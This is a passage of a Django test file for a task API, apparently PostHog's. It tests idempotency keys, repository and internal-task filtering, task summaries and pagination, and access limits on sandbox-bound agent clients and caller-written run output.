            f"/api/projects/@current/tasks/{first.json()['id']}/handoff/", {"user": recipient.id}, format="json"
        )

        second = self._create(profile="test.public", idempotency_key="retry-4")

        self.assertEqual(handoff.status_code, status.HTTP_200_OK, handoff.json())
        self.assertEqual(second.status_code, status.HTTP_409_CONFLICT)
        self.assertEqual(second.json()["code"], "idempotency_key_reused")
        self.assertNotIn("id", second.json())

    def test_keys_belong_to_the_user_who_sent_them(self) -> None:
        first = self._create(profile="test.public", idempotency_key="shared")
        self.client.force_authenticate(self.create_organization_user())

        second = self._create(profile="test.public", idempotency_key="shared")

        self.assertEqual(second.status_code, status.HTTP_201_CREATED)
        self.assertNotEqual(first.json()["id"], second.json()["id"])

    def test_a_key_cannot_reach_a_task_a_server_created(self) -> None:
        server_task = Task.objects.create(
            team=self.team,
            title="Server task",
            origin_product=Task.OriginProduct.SIGNAL_REPORT,
            origin_key="server-key",
            idempotency_key="server-key",
        )

        response = self._create(profile="test.public", idempotency_key="server-key")

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        self.assertNotEqual(response.json()["id"], str(server_task.id))

    def test_a_create_that_loses_a_race_for_its_key_returns_the_winner(self) -> None:
        first = self._create(profile="test.public", idempotency_key="race")
        find = tasks_facade.find_task_for_idempotency_key
        lookups: list[int] = []

        def miss_the_first_lookup(*args: Any, **kwargs: Any) -> Any:
            lookups.append(1)
            return None if len(lookups) == 1 else find(*args, **kwargs)

        with patch.object(tasks_facade, "find_task_for_idempotency_key", side_effect=miss_the_first_lookup):
            second = self._create(profile="test.public", idempotency_key="race")

        self.assertEqual(second.status_code, status.HTTP_200_OK)
        self.assertEqual(second.json()["id"], first.json()["id"])

    @parameterized.expand(
        [
            ("origin_omitted", {}, "user"),
            ("user_created", {"origin_product": "user_created"}, "user"),
            ("mcp_analytics", {"origin_product": "mcp_analytics"}, "mcp_analytics"),
            ("hogdesk", {"origin_product": "hogdesk"}, "hogdesk"),
            ("posthog_ai", {"origin_product": "posthog_ai"}, "posthog_ai"),
        ]
    )
    def test_an_origin_only_create_stores_the_public_profile_of_its_origin(
        self, _name: str, payload: dict[str, Any], profile_key: str
    ) -> None:
        response = self._create(**payload)

        self.assertEqual(response.status_code, status.HTTP_201_CREATED, response.json())
        task = Task.objects.get(id=response.json()["id"])
        self.assertEqual((task.profile, task.options, task.source_kind), (profile_key, None, None))

    def test_an_origin_only_create_without_a_public_profile_is_refused_like_a_reserved_origin(self) -> None:
        response = self._create(origin_product="error_tracking")

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST, response.json())
        self.assertEqual(response.json()["attr"], "origin_product")
        self.assertIn("reserved for server-created tasks", response.json()["detail"])
        self.assertFalse(Task.objects.filter(team=self.team).exists())

    @parameterized.expand(
        [
            ("origin_only", {}, True),
            ("profile_only", {"profile": "test.public"}, True),
            ("profile_and_options", {"profile": "test.public", "options": {"runtime": "pi"}}, False),
            ("profile_and_key", {"profile": "test.public", "idempotency_key": "warm-1"}, False),
        ]
    )
    @patch("products.tasks.backend.facade.api._find_idling_warm_run", return_value=None)
    def test_only_a_plain_create_looks_for_a_warm_run_to_reuse(
        self, _name: str, payload: dict[str, Any], looks: bool, mock_find_warm_run
    ) -> None:
        response = self._create(branch="main", **payload)

        self.assertEqual(response.status_code, status.HTTP_201_CREATED, response.json())
        self.assertEqual(mock_find_warm_run.called, looks)


class TestTaskRepositoriesAction(BaseTaskAPITest):
    def test_returns_distinct_sorted_repositories(self):
        Task.objects.create(
            team=self.team,
            title="T1",
            description="",
            origin_product=Task.OriginProduct.USER_CREATED,
            repository="posthog/posthog-js",
        )
        Task.objects.create(
            team=self.team,
            title="T2",
            description="",
            origin_product=Task.OriginProduct.USER_CREATED,
            repository="posthog/posthog",
            repositories=["posthog/posthog", "posthog/code"],
        )
        # Duplicate of an existing repo should be collapsed.
        Task.objects.create(
            team=self.team,
            title="T3",
            description="",
            origin_product=Task.OriginProduct.USER_CREATED,
            repository="posthog/posthog",
        )
        # Null and empty repositories should be excluded.
        Task.objects.create(
            team=self.team,
            title="T4",
            description="",
            origin_product=Task.OriginProduct.USER_CREATED,
            repository=None,
        )

        response = self.client.get("/api/projects/@current/tasks/repositories/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        self.assertEqual(
            response.json(),
            {"repositories": ["posthog/code", "posthog/posthog", "posthog/posthog-js"]},
        )

    def test_excludes_soft_deleted_tasks(self):
        active = Task.objects.create(
            team=self.team,
            title="Active",
            description="",
            origin_product=Task.OriginProduct.USER_CREATED,
            repository="posthog/posthog",
        )
        deleted = Task.objects.create(
            team=self.team,
            title="Deleted",
            description="",
            origin_product=Task.OriginProduct.USER_CREATED,
            repository="gone/repo",
        )
        deleted.soft_delete()

        response = self.client.get("/api/projects/@current/tasks/repositories/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["repositories"], [active.repository])

    def test_excludes_internal_tasks(self):
        Task.objects.create(
            team=self.team,
            title="Public",
            description="",
            origin_product=Task.OriginProduct.USER_CREATED,
            repository="posthog/public",
        )
        Task.objects.create(
            team=self.team,
            title="Internal",
            description="",
            origin_product=Task.OriginProduct.USER_CREATED,
            repository="posthog/internal",
            internal=True,
        )

        response = self.client.get("/api/projects/@current/tasks/repositories/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["repositories"], ["posthog/public"])

    def test_scoped_to_team(self):
        Task.objects.create(
            team=self.team,
            title="Mine",
            description="",
            origin_product=Task.OriginProduct.USER_CREATED,
            repository="posthog/mine",
        )

        other_team = Team.objects.create(organization=self.organization, name="Other Team")
        Task.objects.create(
            team=other_team,
            title="Not mine",
            description="",
            origin_product=Task.OriginProduct.USER_CREATED,
            repository="posthog/not-mine",
        )

        response = self.client.get("/api/projects/@current/tasks/repositories/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["repositories"], ["posthog/mine"])


class TestTaskInternalFilterAPI(BaseTaskAPITest):
    def setUp(self):
        super().setUp()
        self.external_task = self.create_task("External Task")
        self.internal_task = Task.objects.create(
            team=self.team,
            title="Internal Task",
            description="Internal Description",
            origin_product=Task.OriginProduct.USER_CREATED,
            internal=True,
        )

    def test_list_excludes_internal_tasks_by_default(self):
        response = self.client.get("/api/projects/@current/tasks/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        task_ids = [t["id"] for t in data["results"]]
        self.assertIn(str(self.external_task.id), task_ids)
        self.assertNotIn(str(self.internal_task.id), task_ids)

    def test_list_internal_true_shows_only_internal_tasks(self):
        # `internal=true` narrows to only-internal tasks for any team member — it's a visibility toggle,
        # not a staff/DEBUG gate (task visibility is the real access boundary).
        self.assertFalse(self.user.is_staff)
        with self.settings(DEBUG=False):
            response = self.client.get("/api/projects/@current/tasks/?internal=true")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        task_ids = [t["id"] for t in data["results"]]
        self.assertNotIn(str(self.external_task.id), task_ids)
        self.assertIn(str(self.internal_task.id), task_ids)

    def test_list_internal_false_excludes_internal_tasks(self):
        response = self.client.get("/api/projects/@current/tasks/?internal=false")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        task_ids = [t["id"] for t in data["results"]]
        self.assertIn(str(self.external_task.id), task_ids)
        self.assertNotIn(str(self.internal_task.id), task_ids)

    def test_list_internal_all_includes_both_for_non_staff(self):
        # `internal=all` surfaces internal tasks to any team member without a staff/DEBUG requirement —
        # the internal flag is a default-visibility toggle, not an access gate (task visibility is).
        self.assertFalse(self.user.is_staff)
        with self.settings(DEBUG=False):
            response = self.client.get("/api/projects/@current/tasks/?internal=all")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        task_ids = [t["id"] for t in response.json()["results"]]
        self.assertIn(str(self.external_task.id), task_ids)
        self.assertIn(str(self.internal_task.id), task_ids)

    def test_internal_field_in_response(self):
        response = self.client.get(f"/api/projects/@current/tasks/{self.external_task.id}/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertFalse(response.json()["internal"])

    def test_retrieve_internal_task_by_id(self):
        response = self.client.get(f"/api/projects/@current/tasks/{self.internal_task.id}/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertTrue(response.json()["internal"])

    def test_origin_key_in_response(self):
        self.external_task.origin_key = "desktop_onboarding_session:42"
        self.external_task.save(update_fields=["origin_key"])
        response = self.client.get(f"/api/projects/@current/tasks/{self.external_task.id}/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["origin_key"], "desktop_onboarding_session:42")
        self.assertIsNone(
            self.client.get(f"/api/projects/@current/tasks/{self.internal_task.id}/").json()["origin_key"]
        )

    def test_internal_field_defaults_to_false_on_create(self):
        response = self.client.post(
            "/api/projects/@current/tasks/",
            {"title": "Normal Task", "description": "No internal flag"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        self.assertFalse(response.json()["internal"])


_PR_URL = "https://github.com/posthog/posthog-js/pull/1"
_OTHER_PR_URL = "https://github.com/posthog/posthog-js/pull/2"


class TestTaskSummariesAPI(BaseTaskAPITest):
    SUMMARIES_URL = "/api/projects/@current/tasks/summaries/"
    SUMMARY_FIELDS = {
        "id",
        "title",
        "repository",
        "created_by_id",
        "created_at",
        "updated_at",
        "origin_product",
        "latest_run",
        "status",
        "status_reason",
    }

    def post_summaries(self, ids):
        return self.client.post(self.SUMMARIES_URL, {"ids": ids}, format="json")

    def assertReturnsTaskIds(self, response, expected_ids):
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(
            sorted(t["id"] for t in response.json()["results"]),
            sorted(str(i) for i in expected_ids),
        )

    def test_summaries_returns_only_requested_ids_scoped_to_team(self):
        task_a = self.create_task("Task A")
        task_b = self.create_task("Task B")
        self.create_task("Task C")
        other_team = Team.objects.create(organization=self.organization, name="Other Team")
        other_task = Task.objects.create(
            team=other_team, title="Other", description="", origin_product=Task.OriginProduct.USER_CREATED
        )

        response = self.post_summaries([str(task_a.id), str(task_b.id), str(other_task.id), str(uuid.uuid4())])

        self.assertReturnsTaskIds(response, [task_a.id, task_b.id])

    def test_summaries_returns_internal_tasks_when_requested_by_id(self):
        internal_task = Task.objects.create(
            team=self.team,
            title="Internal",
            description="",
            origin_product=Task.OriginProduct.USER_CREATED,
            internal=True,
        )

        response = self.post_summaries([str(internal_task.id)])

        self.assertReturnsTaskIds(response, [internal_task.id])

    def test_summaries_latest_run_ignores_mismatched_run_team(self):
        task = self.create_task("Team-scoped summary run")
        other_team = Team.objects.create(organization=self.organization, name="Other Team")
        valid_run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.QUEUED,
            environment=TaskRun.Environment.LOCAL,
        )
        TaskRun.objects.create(
            task=task,
            team=other_team,
            status=TaskRun.Status.IN_PROGRESS,
            environment=TaskRun.Environment.CLOUD,
        )

        response = self.post_summaries([str(task.id)])

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        [payload] = response.json()["results"]
        self.assertEqual(
            payload["latest_run"],
            {
                "id": str(valid_run.id),
                "status": valid_run.status,
                "environment": valid_run.environment,
                "mode": "background",
                "pr_url": None,
                "pr_state": None,
                "task_summary": None,
            },
        )

    @parameterized.expand(
        [
            ("background_run", {}, "background"),
            ("interactive_run", {"mode": "interactive"}, "interactive"),
            ("no_runs", None, None),
        ]
    )
    def test_summaries_response_shape(self, _name, run_state, expected_mode):
        task = self.create_task("Task")
        run = (
            TaskRun.objects.create(
                team=self.team,
                task=task,
                status=TaskRun.Status.IN_PROGRESS,
                environment=TaskRun.Environment.LOCAL,
                state=run_state,
            )
            if run_state is not None
            else None
        )

        response = self.post_summaries([str(task.id)])

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        [payload] = response.json()["results"]
        self.assertEqual(set(payload.keys()), self.SUMMARY_FIELDS)
        self.assertEqual(payload["created_by_id"], self.user.id)
        expected_run = (
            {
                "id": str(run.id),
                "status": run.status,
                "environment": run.environment,
                "mode": expected_mode,
                "pr_url": None,
                "pr_state": None,
                "task_summary": None,
            }
            if run
            else None
        )
        self.assertEqual(payload["latest_run"], expected_run)

    @parameterized.expand(
        [
            ("no_pr", {}, None, None),
            ("null_output", None, None, None),
            ("invalid_pr_url", {"pr_url": {"unexpected": "value"}}, None, None),
            ("pr_without_state", {"pr_url": _PR_URL}, _PR_URL, "unknown"),
            ("invalid_pr_state", {"pr_url": _PR_URL, "pr_state": "unexpected"}, _PR_URL, "unknown"),
            ("open_pr", {"pr_url": _PR_URL, "pr_state": "open"}, _PR_URL, "open"),
            ("merged_by_state", {"pr_url": _PR_URL, "pr_state": "merged"}, _PR_URL, "merged"),
            ("merged_by_webhook_flag", {"pr_url": _PR_URL, "pr_state": "open", "pr_merged": True}, _PR_URL, "merged"),
        ]
    )
    def test_summaries_latest_run_pull_request(self, _name, output, expected_pr_url, expected_pr_state):
        task = self.create_task("Task")
        TaskRun.objects.create(
            team=self.team,
            task=task,
            status=TaskRun.Status.COMPLETED,
            environment=TaskRun.Environment.CLOUD,
            output=output,
        )

        response = self.post_summaries([str(task.id)])

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        [payload] = response.json()["results"]
        self.assertEqual(payload["latest_run"]["pr_url"], expected_pr_url)
        self.assertEqual(payload["latest_run"]["pr_state"], expected_pr_state)

    def test_summaries_refresh_latest_pr_in_two_queries(self):
        tasks = [self.create_task(f"Task {index}") for index in range(3)]
        task_updated_at = tasks[0].updated_at
        for task in tasks:
            TaskRun.objects.create(
                team=self.team,
                task=task,
                status=TaskRun.Status.COMPLETED,
                output={"pr_url": _PR_URL, "pr_state": "open"},
            )
        latest_pr_url = "https://github.com/example/project/pull/2"
        latest_run = TaskRun.objects.create(
            team=self.team,
            task=tasks[0],
            status=TaskRun.Status.COMPLETED,
            output={"pr_url": latest_pr_url, "pr_state": "open", "pr_merged": False},
        )
        for pr_state, pr_merged, expected_state in [
            ("open", False, "open"),
            ("closed", False, "closed"),
            ("open", True, "merged"),
        ]:
            with self.subTest(pr_state=pr_state, pr_merged=pr_merged):
                TaskRun.update_output_atomic(latest_run.id, updates={"pr_state": pr_state, "pr_merged": pr_merged})
                with self.assertNumQueries(2):
                    summaries, count = tasks_facade.get_task_summaries(
                        self.team.id, self.user.id, ids=[task.id for task in tasks]
                    )
                self.assertEqual(len(summaries), len(tasks))
                self.assertEqual(count, len(tasks))
                summary = next(summary for summary in summaries if summary.id == tasks[0].id)
                assert summary.latest_run is not None
                self.assertEqual(str(summary.latest_run.id), str(latest_run.id))
                self.assertEqual(summary.latest_run.pr_url, latest_pr_url)
                self.assertEqual(summary.latest_run.pr_state, expected_state)
                tasks[0].refresh_from_db()
                self.assertEqual(tasks[0].updated_at, task_updated_at)
                self.assertEqual(summary.updated_at, task_updated_at)

    def test_summaries_returns_the_latest_inherited_task_summary(self):
        task = self.create_task("Task")
        TaskRun.objects.create(
            team=self.team,
            task=task,
            status=TaskRun.Status.IN_PROGRESS,
            state={"prior_run_summary": "Resolving review comments"},
        )

        response = self.post_summaries([str(task.id)])

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        [payload] = response.json()["results"]
        self.assertEqual(payload["latest_run"]["task_summary"], "Resolving review comments")

    @parameterized.expand([(True, "Private workflow context"), (False, None)])
    def test_workflow_summaries_are_visible_only_to_the_owner(self, is_owner, expected_summary):
        owner = self.user if is_owner else self.create_organization_user("workflow-owner")
        task = self.create_task("Workflow task", created_by=owner)
        task.origin_product = Task.OriginProduct.WORKFLOW
        task.save(update_fields=["origin_product"])
        run = TaskRun.objects.create(
            team=self.team,
            task=task,
            status=TaskRun.Status.IN_PROGRESS,
            state={"task_summary": "Private workflow context", "task_tags": ["private-tag"]},
        )
        expected_tags = ["private-tag"] if is_owner else []

        summaries_response = self.post_summaries([str(task.id)])
        detail_response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/")

        self.assertEqual(summaries_response.status_code, status.HTTP_200_OK)
        [payload] = summaries_response.json()["results"]
        self.assertEqual(payload["latest_run"]["task_summary"], expected_summary)
        self.assertEqual(detail_response.status_code, status.HTTP_200_OK)
        self.assertEqual(detail_response.json()["task_summary"], expected_summary)
        self.assertEqual(detail_response.json()["task_tags"], expected_tags)

        set_output_response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/set_output/",
            {"output": {"note": "done"}},
            format="json",
        )
        self.assertEqual(set_output_response.status_code, status.HTTP_200_OK)
        self.assertEqual(set_output_response.json()["task_summary"], expected_summary)
        self.assertEqual(set_output_response.json()["task_tags"], expected_tags)

        for basic in ("true", "false"):
            with self.subTest(basic=basic):
                list_response = self.client.get(f"/api/projects/@current/tasks/?limit=1&basic={basic}")
                self.assertEqual(list_response.status_code, status.HTTP_200_OK)
                [listed_task] = list_response.json()["results"]
                self.assertEqual(listed_task["id"], str(task.id))
                self.assertEqual(listed_task["latest_run"]["task_summary"], expected_summary)

    def test_summaries_paginates_large_id_sets(self):
        tasks = [self.create_task(f"Task {i}") for i in range(3)]
        ids = [str(t.id) for t in tasks]

        response = self.client.post(f"{self.SUMMARIES_URL}?limit=2", {"ids": ids}, format="json")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        payload = response.json()
        self.assertEqual(payload["count"], 3)
        self.assertEqual(len(payload["results"]), 2)
        self.assertIsNotNone(payload["next"])

        # Follow `next` cursor; combined results should equal the full set without duplicates.
        next_url = payload["next"]
        next_path = next_url[next_url.index("/api/") :]
        response2 = self.client.post(next_path, {"ids": ids}, format="json")
        self.assertEqual(response2.status_code, status.HTTP_200_OK)
        payload2 = response2.json()
        self.assertEqual(len(payload2["results"]), 1)
        self.assertIsNone(payload2["next"])
        seen_ids = [r["id"] for r in payload["results"]] + [r["id"] for r in payload2["results"]]
        self.assertEqual(sorted(seen_ids), sorted(ids))
        self.assertEqual(len(set(seen_ids)), 3)

    def test_summaries_apply_the_page_limit_in_the_database(self):
        tasks = [self.create_task(f"Task {i}") for i in range(3)]

        with CaptureQueriesContext(connection) as queries:
            summaries, count = tasks_facade.get_task_summaries(
                self.team.id,
                self.user.id,
                ids=[task.id for task in tasks],
                limit=2,
            )

        self.assertEqual(count, 3)
        self.assertEqual(len(summaries), 2)
        summary_queries = [query["sql"] for query in queries if "task_summary" in query["sql"]]
        self.assertEqual(len(summary_queries), 1)
        self.assertIn("LIMIT 2", summary_queries[0])

    @parameterized.expand(
        [
            ("empty", lambda: []),
            ("invalid_uuid", lambda: ["not-a-uuid"]),
        ]
    )
    def test_summaries_rejects_invalid_payload(self, _name, ids_factory):
        response = self.post_summaries(ids_factory())
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)


class TestTaskRunAPI(BaseTaskAPITest):
    @parameterized.expand([(False,), (True,)])
    @patch("products.tasks.backend.models.TaskRun.publish_stream_state_event")
    def test_patch_cannot_forge_startup_outcomes(self, sandbox_agent: bool, _mock_publish) -> None:
        task = self.create_task()
        attempt = {
            "started_at": django_timezone.now().isoformat(),
            "repository": "example/research",
            "provider": "claude",
            "runtime": "gvisor",
        }
        state = {"agent_startup_attempt": attempt, "agent_startup_success": attempt}
        run = TaskRun.objects.create(team=self.team, task=task, status=TaskRun.Status.IN_PROGRESS, state=state)
        client = self._sandbox_oauth_client(task.id, internal_scope=True) if sandbox_agent else self.client
        forged = {
            "agent_startup_attempt": {**attempt, "provider": "pi"},
            "agent_startup_success": {**attempt, "provider": "pi"},
            "startup_failure": {
                "provider": "claude",
                "phase": "sdk_initialization",
                "reason": "proxy_invalid",
                "retryability": "requires_action",
            },
            "startup_started_at": "forged",
            "startup_completed_at": "forged",
            "startup_provider": "pi",
            "startup_runtime": "vm",
        }
        for payload in [
            {"state": forged},
            {"state_remove_keys": list(forged)},
            {"state_append": forged},
        ]:
            response = client.patch(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/", payload, format="json")
            assert response.status_code == status.HTTP_200_OK
            run.refresh_from_db()
            assert {key: run.state.get(key) for key in forged} == {key: state.get(key) for key in forged}

    def _create_run_for_origin(self, origin_product: Task.OriginProduct) -> tuple[Task, TaskRun]:
        task = Task.objects.create(
            team=self.team,
            created_by=self.user,
            title="Install PostHog",
            description="Set up PostHog",
            origin_product=origin_product,
            repository="posthog/posthog-js",
        )
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            environment=TaskRun.Environment.CLOUD,
            branch="posthog-code/install-posthog",
        )
        return task, run

    def test_list_runs_with_malformed_task_id_returns_404(self):
        # A non-UUID task id in the URL must 404, not 500 through the UUIDField filter.
        response = self.client.get("/api/projects/@current/tasks/not-a-uuid/runs/")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)
        task = self.create_task()
        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/not-a-uuid/")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    @patch("products.tasks.backend.models.TaskRun.publish_stream_state_event")
    def test_task_bound_sandbox_can_update_only_its_task(self, _mock_publish_stream_state_event: MagicMock):
        owner = self.create_organization_user("sandbox-owner")
        bound_task = self.create_task(created_by=owner)
        bound_run = TaskRun.objects.create(
            task=bound_task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            state={"analytics_query_context": [None]},
        )
        other_task = self.create_task(created_by=owner)
        other_run = TaskRun.objects.create(task=other_task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        client = self._sandbox_oauth_client(bound_task.id)

        allowed = client.patch(
            f"/api/projects/@current/tasks/{bound_task.id}/runs/{bound_run.id}/",
            {"stage": "build"},
            format="json",
        )
        denied = client.patch(
            f"/api/projects/@current/tasks/{other_task.id}/runs/{other_run.id}/",
            {"stage": "build"},
            format="json",
        )

        self.assertEqual(allowed.status_code, status.HTTP_200_OK)
        self.assertEqual(denied.status_code, status.HTTP_404_NOT_FOUND)
        successor = TaskRun.objects.create(task=bound_task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        later_client = self._sandbox_oauth_client(bound_task.id, client_id=ARRAY_APP_CLIENT_ID_US)
        for method in (later_client.get, later_client.patch):
            response = method(f"/api/projects/@current/tasks/{bound_task.id}/runs/{bound_run.id}/")
            self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        successor.refresh_from_db()
        successor.state["resume_from_run_id"] = str(bound_run.id)
        successor.save(update_fields=["state"])
        resumed = later_client.get(f"/api/projects/@current/tasks/{bound_task.id}/runs/{bound_run.id}/")
        self.assertEqual(resumed.status_code, status.HTTP_200_OK)
        self.assertEqual(
            resumed.json()["log_url"], f"/api/projects/{self.team.id}/tasks/{bound_task.id}/runs/{bound_run.id}/logs/"
        )
        denied_write = later_client.patch(
            f"/api/projects/@current/tasks/{bound_task.id}/runs/{bound_run.id}/", {"stage": "plan"}, format="json"
        )
        self.assertEqual(denied_write.status_code, status.HTTP_403_FORBIDDEN)
        other_run.refresh_from_db()
        self.assertIsNone(other_run.stage)

    def test_task_bound_sandbox_can_set_and_read_a_summary(self):
        owner = self.create_organization_user("summary-owner")
        task = self.create_task(created_by=owner)
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            state={"prior_run_summary": "Reading the existing code", "prior_run_tags": ["research"]},
        )
        client = self._sandbox_oauth_client(task.id)

        initial = client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/")
        updated = client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/set_summary/",
            {"summary": "Writing the fix", "tags": ["bug-fix", "feature-flags", "bug-fix"]},
            format="json",
        )
        summary_only = client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/set_summary/",
            {"summary": "Opening the PR"},
            format="json",
        )

        self.assertEqual(initial.status_code, status.HTTP_200_OK)
        self.assertEqual(initial.json()["task_summary"], "Reading the existing code")
        self.assertEqual(initial.json()["task_tags"], ["research"])
        self.assertEqual(updated.status_code, status.HTTP_200_OK)
        self.assertEqual(updated.json()["task_summary"], "Writing the fix")
        self.assertEqual(updated.json()["task_tags"], ["bug-fix", "feature-flags"])
        self.assertEqual(summary_only.status_code, status.HTTP_200_OK)
        self.assertEqual(summary_only.json()["task_summary"], "Opening the PR")
        self.assertEqual(summary_only.json()["task_tags"], ["bug-fix", "feature-flags"])
        self.assertEqual(set(task.tagged_items.values_list("tag__name", flat=True)), {"bug-fix", "feature-flags"})

        cleared = client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/set_summary/",
            {"summary": "Opening the PR", "tags": []},
            format="json",
        )

        self.assertEqual(cleared.status_code, status.HTTP_200_OK)
        self.assertEqual(cleared.json()["task_tags"], [])
        self.assertFalse(task.tagged_items.exists())
        self.assertFalse(Tag.objects.filter(team=self.team, name__in=["bug-fix", "feature-flags"]).exists())

    def test_unbound_sandbox_scope_does_not_bypass_task_visibility(self):
        owner = self.create_organization_user("sandbox-owner")
        task = self.create_task(created_by=owner)
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        client = self._sandbox_oauth_client(task.id, bound=False, internal_scope=True)

        response = client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/")

        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    @parameterized.expand(
        [
            (Task.OriginProduct.BUSINESS_KNOWLEDGE,),
            (Task.OriginProduct.ACCOUNT_AUDIT,),
        ]
    )
    def test_only_the_task_bound_sandbox_reads_a_product_private_task(self, origin_product):
        private_task = Task.objects.create(
            team=self.team,
            created_by=self.user,
            title="Question",
            description="Answer from business knowledge",
            origin_product=origin_product,
        )
        other_task = self.create_task()
        own_sandbox = self._sandbox_oauth_client(private_task.id)
        other_sandbox = self._sandbox_oauth_client(other_task.id, client_id=POSTHOG_AI_APP_CLIENT_ID_DEV)
        url = f"/api/projects/@current/tasks/{private_task.id}/"

        own = own_sandbox.get(url)

        self.assertEqual(own.status_code, status.HTTP_200_OK)
        self.assertEqual(own.json()["description"], "Answer from business knowledge")
        self.assertEqual(other_sandbox.get(url).status_code, status.HTTP_404_NOT_FOUND)
        self.assertEqual(self.client.get(url).status_code, status.HTTP_404_NOT_FOUND)

    @parameterized.expand(
        [
            # Both caller-controlled output writers have to enforce this: the dedicated set_output
            # action and the generic run PATCH, which merges `output` just the same.
            (endpoint, case_name, webhook_flag, caller_pr_url, expected)
            for endpoint in ("set_output/", "")
            for case_name, webhook_flag, caller_pr_url, expected in [
                ("caller_cannot_forge", None, _PR_URL, False),
                ("webhook_flag_survives_caller_write", True, _PR_URL, True),
                # The attestation is about one PR — repointing the run drops it rather than
                # transferring GitHub's word about the old PR onto a new one.
                ("flag_dropped_when_caller_changes_pr", True, _OTHER_PR_URL, False),
            ]
        ]
    )
    @patch("products.tasks.backend.facade.api._post_slack_update_for_pr")
    @patch("products.tasks.backend.models.TaskRun.emit_progress_event")
    @patch("products.tasks.backend.models.TaskRun.publish_stream_state_event")
    def test_caller_output_writes_never_set_pr_merged(
        self,
        endpoint: str,
        _case_name: str,
        webhook_flag: bool | None,
        caller_pr_url: str,
        expected: bool,
        _mock_publish_stream_state_event: MagicMock,
        _mock_emit_progress_event: MagicMock,
        _mock_post_slack_update_for_pr: MagicMock,
    ) -> None:
        # pr_merged is GitHub's word that the PR merged, and signals reads it to decide refund
        # finality — so a task:write caller must not be able to write, clear, or move it.
        task, run = self._create_run_for_origin(Task.OriginProduct.USER_CREATED)
        if webhook_flag is not None:
            run.output = {"pr_url": _PR_URL, "pr_merged": webhook_flag}
            run.save(update_fields=["output"])

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/{endpoint}",
            {"output": {"pr_url": caller_pr_url, "pr_merged": True}},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        run.refresh_from_db()
        self.assertEqual((run.output or {}).get("pr_merged", False), expected)

    @patch("products.tasks.backend.facade.api._post_slack_update_for_pr")
    @patch("products.tasks.backend.models.TaskRun.emit_progress_event")
    @patch("products.tasks.backend.models.TaskRun.publish_stream_state_event")
    @patch("posthog.tasks.email.send_wizard_pr_ready_email.delay")
    def test_onboarding_pr_url_enqueues_pr_ready_email_once(
        self,
        mock_send_wizard_pr_ready_email: MagicMock,
        _mock_publish_stream_state_event: MagicMock,
        _mock_emit_progress_event: MagicMock,
        _mock_post_slack_update_for_pr: MagicMock,
    ) -> None:
        task, run = self._create_run_for_origin(Task.OriginProduct.ONBOARDING)
        pr_url = "https://github.com/posthog/posthog-js/pull/1"

        with self.captureOnCommitCallbacks(execute=True):
            response = self.client.patch(
                f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/",
                {"output": {"pr_url": pr_url}},
                format="json",
            )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        mock_send_wizard_pr_ready_email.assert_called_once_with(str(run.id))
        task.refresh_from_db()
        task_state = task.state or {}
        self.assertEqual(task_state["pr_ready_email_pr_url"], pr_url)
        self.assertIn("pr_ready_email_queued_at", task_state)
        self.assertNotIn("pr_ready_email_sent_at", task_state)

        with self.captureOnCommitCallbacks(execute=True):
            response = self.client.patch(
                f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/",
                {"output": {"pr_url": pr_url}},
                format="json",
            )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        mock_send_wizard_pr_ready_email.assert_called_once_with(str(run.id))

    @parameterized.expand(
        [
            ("wrong_host", "https://example.com/posthog/posthog-js/pull/1"),
            ("wrong_repository", "https://github.com/posthog/posthog/pull/1"),
            ("not_a_pull_request", "https://github.com/posthog/posthog-js/issues/1"),
            ("with_query", "https://github.com/posthog/posthog-js/pull/1?email=1"),
        ]
